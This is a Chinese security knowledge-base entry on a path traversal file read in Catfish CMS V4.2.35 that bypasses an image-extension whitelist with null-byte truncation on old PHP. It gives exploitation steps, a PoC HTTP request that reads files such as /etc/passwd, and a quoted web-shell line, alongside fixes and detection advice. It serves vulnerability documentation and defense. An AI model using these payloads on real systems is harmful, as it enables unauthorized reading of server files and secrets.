---
id: web-generic-file-inclusion-catfish-multimedia-plugins-path-traversal-null-byte
title: Catfish CMS V4.2.35 multimedia/index.php 把 path 拼进 plugins/ 后 file_get_contents：路径穿越读文件，isImage 扩展名校验被 PHP<5.3.4 空字节截断（%00.jpg）绕过
type: scenario
domain: web
path: web/generic/file-inclusion
technique: catfish-multimedia-plugins-path-traversal-null-byte-isImage-bypass
tags:
- php
- catfish
- cms
- file-read
- path-traversal
- null-byte
- pathinfo
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: Catfish CMS V4.2.35（原文标注）
verification:
  verified_by: V1289
  verified_at: '2026-12-15T05:18:53+08:00'
  notes: 已对照原文与 img/14 核对：multimedia/Index.php file_get_contents(APP_PATH.'plugins/'+$path)，isImage 的 pathinfo 扩展名白名单在 PHP<5.3.4 被 %00.jpg 截断绕过，pathinfo 输出与读取结果与截图一致；原文标注 Catfish CMS V4.2.35，affected_versions 一致；原文“漏洞函数”代码块已含 isImage（原文自身瑕疵），卡按原文结论述旧版无 isImage；未本地复现。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-catfish-multimedia-plugins-path-traversal-null-byte/
draft: false
kb_aliases:
- Catfish CMS 任意文件读取
- 鲇鱼CMS 文件读取
- isImage pathinfo extension 绕过
- file_get_contents 00 截断
- pathinfo %00 jpg
---

## 一句话结论

Catfish CMS V4.2.35 `application/multimedia/controller/Index.php` 的 `index()` 在 `media=image` 且 `isImage(path)` 通过后，`echo file_get_contents(APP_PATH.'plugins/'.$this->filterPath($_GET['path']))`；新版补了 `isImage()`（`pathinfo($image)['extension']` 属 jpeg/jpg/png/gif 才 true），但在 PHP < 5.3.4 下 `pathinfo` 与 `file_get_contents` 都受空字节截断影响：`path=../../.../ctf.php%00.jpg` 时 `extension` 判为 jpg 通过，而底层把 `%00` 之后截断去读 `ctf.php`。

## 原理

- **旧版漏洞点**：
  ```php
  if(Request::instance()->has('path','get') && ... has('ext','get') && ... has('media','get')) {
      if(Request::instance()->get('media') == 'image' && $this->isImage(Request::instance()->get('path')))
          { header("Content-Type: image/".Request::instance()->get('ext'));
            echo file_get_contents(APP_PATH.'plugins/'.$this->filterPath(Request::instance()->get('path'))); exit; }
  }
  ```
  旧版无 `isImage` 直接 `../../` 穿越读任意文件。
- **新版防护**：`isImage()` 取 `pathinfo($image)['extension']`，在 `['jpeg','jpg','png','gif']` 内才放行。
- **绕过（PHP < 5.3.4 空字节截断）**：`path=../../../../ctf.php%00.jpg`（URL 解码后含 NUL）：
  - `pathinfo` 结果为 `["extension"]=>"jpg"`（原截图 `ctf.php%00.jpg` → `extension "jpg"`、`filename "ctf.php "`）通过白名单；
  - C 层字符串在 NUL 处截断，`file_get_contents` 实际打开 `…/ctf.php`。
- **原文测试**：PHP 5.2.7 下 `var_dump(pathinfo($_GET['a'])); echo file_get_contents($_GET['a']);`，`a=ctf.php%00.jpg` 输出 `extension=jpg` 且读出 `<?php system("$_GET['abc']");`。
- **为什么成立**：`pathinfo` 是 PHP 层字符串处理、`file_get_contents` 走 C 字符串，NUL 在两者语义不同；PHP 5.3.4 起各文件函数修复了 NUL 截断。

## 触发条件

- Catfish CMS V4.2.35（或同逻辑版本）；`multimedia/index.php` 的 `index()` 可访问。
- 需要同时传 `path`、`ext`、`media=image` 三参数。
- 绕过新版 `isImage` 需 PHP < 5.3.4（较老环境）。
- 知道目标绝对/相对路径（`APP_PATH.'plugins/'` 前缀下的穿越）。

## 利用步骤

1. 确认路由可访问、`media=image` 分支可达。
2. 老版本：`path=../../../../etc/passwd&ext=jpg&media=image` 直接穿越读。
3. 加了 isImage 的新版：`path=../../../../target/ctf.php%00.jpg&ext=jpg&media=image`（PHP<5.3.4）。
4. 读配置/源码/`/etc/passwd` 等。

## PoC

```http
GET /index.php/multimedia/index/index?media=image&ext=jpg&path=../../../../www/ctf.php%00.jpg HTTP/1.1
Host: target
```

```php
<?php  // 原文测试片段
var_dump(pathinfo($_GET['a']));
echo file_get_contents($_GET['a']);   // a=ctf.php%00.jpg → extension=jpg，读到 ctf.php
```

## 变体与关联

- 同 CMS 其它反射 XSS：[[web-generic-xss-catfish-catfishajax-return-referer-check-reflected]]。
- 同类 `pathinfo`/扩展名白名单 + NUL 截断：见 web/generic/file-inclusion 同层其它卡；`pathinfo` 白名单还常被 `x.php.jpg`、`?`/`#`、Windows 尾点空格绕过（非本卡）。
- 边界：PHP ≥ 5.3.4 无 NUL 截断则需找别的白名单绕过/二次解码。

## 检测与防御

- 修复：不把用户 `path` 拼路径（用白名单/ID 映射）；`realpath` + 前缀校验；升级 PHP。
- 检测：`path` 参数含 `../`、`%00`、`\0`；响应 `Content-Type: image/*` 却回显非图片内容。
- 防御：`file_get_contents` 仅限固定目录；open_basedir。
